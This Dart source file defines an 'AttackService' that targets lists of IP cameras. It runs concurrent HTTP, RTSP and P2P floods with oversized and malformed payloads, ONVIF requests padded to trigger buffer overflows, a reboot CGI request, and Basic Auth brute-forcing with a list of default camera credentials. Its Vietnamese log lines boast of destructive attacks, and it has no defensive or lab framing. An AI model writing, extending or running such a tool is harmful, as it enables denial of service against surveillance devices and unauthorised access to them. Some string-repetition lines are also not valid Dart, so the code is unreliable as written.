import 'dart:io';
import 'dart:convert';
import 'dart:async';
import 'package:http/http.dart' as http;
import 'package:xml/xml.dart';

typedef LogCallback = void Function(String msg);

class AttackService {
  final LogCallback onLog;

  AttackService({required this.onLog});

  Future<void> attackAll(
    List<String> cameras,
    int durationSec,
    int threads,
  ) async {
    final List<Future> attackFutures = [];
    for (final cam in cameras) {
      attackFutures.add(_attackSingleTarget(cam, durationSec, threads));
    }
    await Future.wait(attackFutures);
  }

  Future<void> _attackSingleTarget(
    String target,
    int durationSec,
    int threads,
  ) async {
    int effectiveThreads = threads.clamp(10, 20);
    onLog(
      '💥 TẤN CÔNG HỦY DIỆT $target với $effectiveThreads luồng trong $durationSec giây',
    );

    // Phân bổ luồng: thêm P2P flood
    int httpThreads = (effectiveThreads * 0.5).ceil();
    int rtspThreads = (effectiveThreads * 0.2).ceil();
    int onvifThreads = (effectiveThreads * 0.1).ceil();
    int bruteThreads = (effectiveThreads * 0.1).ceil();
    int p2pThreads =
        effectiveThreads -
        httpThreads -
        rtspThreads -
        onvifThreads -
        bruteThreads;
    if (httpThreads < 2) httpThreads = 2;
    if (rtspThreads < 1 && effectiveThreads > 2) rtspThreads = 1;
    if (onvifThreads < 0) onvifThreads = 0;
    if (bruteThreads < 0) bruteThreads = 0;
    if (p2pThreads < 1 && effectiveThreads > 5) p2pThreads = 1;

    final List<Future> allAttacks = [];
    for (int i = 0; i < httpThreads; i++) {
      allAttacks.add(_httpFlood(target, durationSec, i));
    }
    for (int i = 0; i < rtspThreads; i++) {
      allAttacks.add(_rtspFlood(target, durationSec, i + httpThreads));
    }
    for (int i = 0; i < onvifThreads; i++) {
      allAttacks.add(
        _onvifExploit(target, durationSec, i + httpThreads + rtspThreads),
      );
    }
    for (int i = 0; i < bruteThreads; i++) {
      allAttacks.add(
        _bruteForce(
          target,
          durationSec,
          i + httpThreads + rtspThreads + onvifThreads,
        ),
      );
    }
    for (int i = 0; i < p2pThreads; i++) {
      allAttacks.add(
        _p2pFlood(
          target,
          durationSec,
          i + httpThreads + rtspThreads + onvifThreads + bruteThreads,
        ),
      );
    }

    await Future.wait(allAttacks);
    onLog('💀 Kết thúc tấn công $target (${allAttacks.length} luồng)');
  }

  // HTTP flood siêu nặng
  Future<void> _httpFlood(String target, int durationSec, int threadId) async {
    final stopwatch = Stopwatch()..start();
    int packetCount = 0;
    final List<int> ports = [80, 8080, 8000, 81, 443, 8443, 8888];
    final List<String> payloads = [
      'GET / HTTP/1.1\r\nHost: $target\r\nUser-Agent: Mozilla/5.0 (Crash)\r\nAccept: */*\r\nConnection: keep-alive\r\n\r\n',
      'GET /cgi-bin/guest/Video.cgi HTTP/1.1\r\nHost: $target\r\n\r\n',
      'POST /cgi-bin/admin/reboot.cgi HTTP/1.1\r\nHost: $target\r\nContent-Length: 0\r\n\r\n',
      'GET /onvif/device_service HTTP/1.1\r\nHost: $target\r\n\r\n',
      'POST /onvif/device_service HTTP/1.1\r\nHost: $target\r\nContent-Type: application/soap+xml\r\nContent-Length: 0\r\n\r\n',
      'GET /' + 'A' * 8000 + ' HTTP/1.1\r\nHost: $target\r\n\r\n',
      'POST /cgi-bin/param.cgi HTTP/1.1\r\nHost: $target\r\nContent-Length: 20000\r\n\r\n' +
          'X' * 20000,
    ];

    while (stopwatch.elapsed.inSeconds < durationSec) {
      for (int port in ports) {
        try {
          final socket = await Socket.connect(
            target,
            port,
            timeout: const Duration(milliseconds: 80),
          );
          for (int i = 0; i < 15; i++) {
            for (String payload in payloads) {
              socket.add(utf8.encode(payload));
              await socket.flush();
              packetCount++;
            }
          }
          await socket.close();
          if (packetCount % 200 == 0 && threadId == 0) {
            onLog(
              '   💣 Thread $threadId (HTTP) đã gửi $packetCount gói tới $target:$port',
            );
          }
        } catch (e) {
          if (packetCount % 300 == 0 && threadId == 0 && packetCount > 0) {
            onLog(
              '   ⚠️ Thread $threadId HTTP lỗi: ${e.toString().substring(0, 40)}',
            );
          }
        }
        await Future.delayed(Duration.zero);
      }
    }
  }

  // RTSP flood
  Future<void> _rtspFlood(String target, int durationSec, int threadId) async {
    final stopwatch = Stopwatch()..start();
    int packetCount = 0;
    final List<String> payloads = [
      'OPTIONS rtsp://$target RTSP/1.0\r\nCSeq: 1\r\n\r\n',
      'DESCRIBE rtsp://$target RTSP/1.0\r\nCSeq: 2\r\n\r\n',
      'SETUP rtsp://$target/stream RTSP/1.0\r\nCSeq: 3\r\nTransport: RTP/AVP;unicast;client_port=0-1\r\n\r\n',
      'PLAY rtsp://$target/stream RTSP/1.0\r\nCSeq: 4\r\n\r\n',
      'TEARDOWN rtsp://$target/stream RTSP/1.0\r\nCSeq: 5\r\n\r\n',
      'RTSP/1.0 400 BAD_REQUEST\r\nCSeq: 999\r\n\r\n' + 'X' * 3000,
    ];

    while (stopwatch.elapsed.inSeconds < durationSec) {
      try {
        final socket = await Socket.connect(
          target,
          554,
          timeout: const Duration(milliseconds: 80),
        );
        for (int i = 0; i < 10; i++) {
          for (String payload in payloads) {
            socket.add(utf8.encode(payload));
            await socket.flush();
            packetCount++;
          }
        }
        await socket.close();
        if (packetCount % 150 == 0 && threadId == 0) {
          onLog(
            '   📡 Thread $threadId (RTSP) đã gửi $packetCount gói tới $target:554',
          );
        }
      } catch (e) {
        if (packetCount % 200 == 0 && threadId == 0 && packetCount > 0) {
          onLog(
            '   ⚠️ Thread $threadId RTSP lỗi: ${e.toString().substring(0, 40)}',
          );
        }
      }
      await Future.delayed(Duration.zero);
    }
  }

  // Tấn công ONVIF (SOAP/XML) – khai thác lỗ hổng buffer overflow, command injection
  Future<void> _onvifExploit(
    String target,
    int durationSec,
    int threadId,
  ) async {
    final stopwatch = Stopwatch()..start();
    int requestCount = 0;
    final soapPayload =
        '<?xml version="1.0" encoding="utf-8"?>'
        '<soap:Envelope xmlns:soap="http://www.w3.org/2003/05/soap-envelope">'
        '<soap:Body>'
        '<GetSystemDateAndTime xmlns="http://www.onvif.org/ver10/device/wsdl"/>'
        '</soap:Body>'
        '</soap:Envelope>';

    // Payload gây overflow
    final overflowPayload = 'A' * 5000;

    while (stopwatch.elapsed.inSeconds < durationSec) {
      try {
        final client = http.Client();
        final url = Uri.http(target, '/onvif/device_service');
        final response = await client
            .post(
              url,
              headers: {'Content-Type': 'application/soap+xml'},
              body: soapPayload + overflowPayload,
            )
            .timeout(const Duration(milliseconds: 150));
        requestCount++;
        if (requestCount % 30 == 0 && threadId == 0) {
          onLog(
            '   🧨 Thread $threadId (ONVIF) đã gửi $requestCount yêu cầu tới $target',
          );
        }
        client.close();
      } catch (e) {
        if (requestCount % 40 == 0 && threadId == 0 && requestCount > 0) {
          onLog(
            '   ⚠️ Thread $threadId ONVIF lỗi: ${e.toString().substring(0, 40)}',
          );
        }
      }
      await Future.delayed(Duration.zero);
    }
  }

  // Brute-force HTTP Basic Auth
  Future<void> _bruteForce(String target, int durationSec, int threadId) async {
    final stopwatch = Stopwatch()..start();
    int attemptCount = 0;
    final List<String> creds = [
      'admin:',
      'admin:admin',
      'admin:12345',
      'admin:password',
      'root:',
      'root:root',
      'user:user',
      'admin:1111',
      'admin:1234',
      'administrator:',
      'admin:888888',
      'admin:666666',
      'admin:123456',
      'admin:12345678',
    ];

    while (stopwatch.elapsed.inSeconds < durationSec) {
      for (String cred in creds) {
        try {
          final socket = await Socket.connect(
            target,
            80,
            timeout: const Duration(milliseconds: 60),
          );
          final auth = 'Basic ${base64.encode(utf8.encode(cred))}';
          final payload =
              'GET / HTTP/1.1\r\nHost: $target\r\nAuthorization: $auth\r\n\r\n';
          socket.add(utf8.encode(payload));
          await socket.flush();
          await socket.close();
          attemptCount++;
          if (attemptCount % 80 == 0 && threadId == 0) {
            onLog(
              '   🔑 Thread $threadId (Brute) đã thử $attemptCount lần tới $target',
            );
          }
        } catch (e) {}
        await Future.delayed(Duration.zero);
      }
    }
  }

  // P2P flood – tấn công camera cloud qua cổng UDP/TCP đặc trưng
  Future<void> _p2pFlood(String target, int durationSec, int threadId) async {
    final stopwatch = Stopwatch()..start();
    int packetCount = 0;
    final List<int> p2pPorts = [7000, 8000, 32100, 32101, 32108, 6668, 6667];
    // Gói tin giả lập kết nối P2P (gây buffer overflow, treo xử lý)
    final List<List<int>> payloads = [
      utf8.encode('P2P_CONNECT_REQUEST\x00\x01\x00\x00\xFF\xFF\xFF\xFF'),
      utf8.encode('{\"cmd\":\"login\",\"user\":\"' + 'A' * 2000 + '\"}'),
      utf8.encode('HELLO P2P\x00' * 500),
      utf8.encode('RESET_DEVICE\x00ADMIN\x00' + 'X' * 1500),
      utf8.encode('X' * 4000),
    ];

    while (stopwatch.elapsed.inSeconds < durationSec) {
      for (int port in p2pPorts) {
        // Thử gửi UDP trước (nhanh), nếu lỗi thì dùng TCP
        try {
          final udpSocket = await RawDatagramSocket.bind(
            InternetAddress.anyIPv4,
            0,
          );
          for (int i = 0; i < 20; i++) {
            for (var payload in payloads) {
              udpSocket.send(payload, InternetAddress(target), port);
              packetCount++;
            }
          }
          udpSocket.close();
        } catch (e) {
          // Fallback TCP
          try {
            final socket = await Socket.connect(
              target,
              port,
              timeout: const Duration(milliseconds: 50),
            );
            for (int i = 0; i < 20; i++) {
              for (var payload in payloads) {
                socket.add(payload);
                await socket.flush();
                packetCount++;
              }
            }
            await socket.close();
          } catch (_) {}
        }
        if (packetCount % 200 == 0 && threadId == 0) {
          onLog(
            '   🌀 Thread $threadId (P2P) đã gửi $packetCount gói tới $target:$port',
          );
        }
        await Future.delayed(Duration.zero);
      }
    }
  }
}